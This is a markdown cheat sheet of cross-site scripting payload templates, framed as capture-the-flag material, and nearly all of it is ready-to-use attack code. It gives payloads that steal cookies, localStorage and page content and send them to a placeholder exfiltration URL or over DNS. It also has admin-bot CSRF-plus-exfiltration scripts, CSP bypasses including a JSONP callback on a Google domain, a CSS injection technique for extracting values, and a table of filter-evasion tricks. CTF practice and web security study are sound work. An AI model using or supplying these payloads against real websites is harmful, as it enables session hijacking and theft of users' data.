# XSS Payload Templates for CTF

Fill in `EXFIL_URL` with your listener (xss-exfil-server.py or webhook.site).
Fill in `INJECT_POINT` context as needed.

## Cookie steal (most common CTF pattern)

### Basic (no CSP)
```html
<script>fetch('EXFIL_URL?c='+document.cookie)</script>
```

### img tag (bypasses some filters)
```html
<img src=x onerror="fetch('EXFIL_URL?c='+document.cookie)">
```

### SVG (bypasses tag allowlists)
```html
<svg/onload="fetch('EXFIL_URL?c='+document.cookie)">
```

### No parentheses (filter bypass)
```html
<img src=x onerror="location='EXFIL_URL?c='+document.cookie">
```

### URL-encoded (double-encode if needed)
```
%3Cscript%3Efetch('EXFIL_URL?c='+document.cookie)%3C/script%3E
```

## localStorage / sessionStorage steal

```html
<script>fetch('EXFIL_URL?ls='+btoa(JSON.stringify(localStorage)))</script>
```

## DOM content extraction (flag in page)

```html
<script>fetch('EXFIL_URL?html='+btoa(document.body.innerHTML))</script>
```

## Admin-bot specific patterns

### Steal cookie + redirect
```html
<script>
new Image().src='EXFIL_URL?c='+document.cookie;
</script>
```

### Steal via DNS (when HTTP exfil is blocked)
```html
<script>
var c = document.cookie.replace(/[^a-zA-Z0-9]/g,'x');
new Image().src='http://'+c+'.YOUR_DOMAIN/x.gif';
</script>
```

### Perform action as admin (CSRF + exfil)
```html
<script>
fetch('/admin/flag').then(r=>r.text()).then(t=>fetch('EXFIL_URL?f='+btoa(t)));
</script>
```

### Fetch admin panel content
```html
<script>
fetch('/admin').then(r=>r.text()).then(t=>{
  fetch('EXFIL_URL',{method:'POST',body:t});
});
</script>
```

## CSP bypass payloads

### JSONP on allowed CDN (e.g., accounts.google.com)
```html
<script src="https://accounts.google.com/o/oauth2/revoke?callback=fetch('EXFIL_URL?c='+document.cookie)//"></script>
```

### base tag hijack (missing base-uri in CSP)
```html
<base href="EXFIL_URL">
```

### meta refresh (bypasses script-src)
```html
<meta http-equiv="refresh" content="0;url=EXFIL_URL?c=">
```

### style-based exfil (CSS injection, no script needed)
```css
input[value^="flag{a"] { background: url('EXFIL_URL?v=flag{a'); }
input[value^="flag{b"] { background: url('EXFIL_URL?v=flag{b'); }
/* generate one rule per character per position */
```

## Filter bypass techniques

| Filter | Bypass |
|:-------|:-------|
| `<script>` blocked | `<ScRiPt>`, `<script/src=...>`, `<script\x0a>` |
| `on*` events blocked | `<details open ontoggle=...>`, `<input onfocus=... autofocus>` |
| `(` and `)` blocked | Template literals: `` alert`1` ``, `location='url'` |
| Quotes blocked | String.fromCharCode, template literals |
| `.` blocked in domain | Use IP decimal: `http://2130706433/` = `http://127.0.0.1/` |
| URL scheme blocked | `//EXFIL_URL` (protocol-relative) |
| `fetch` blocked | `new Image().src=`, `navigator.sendBeacon()`, `XMLHttpRequest` |
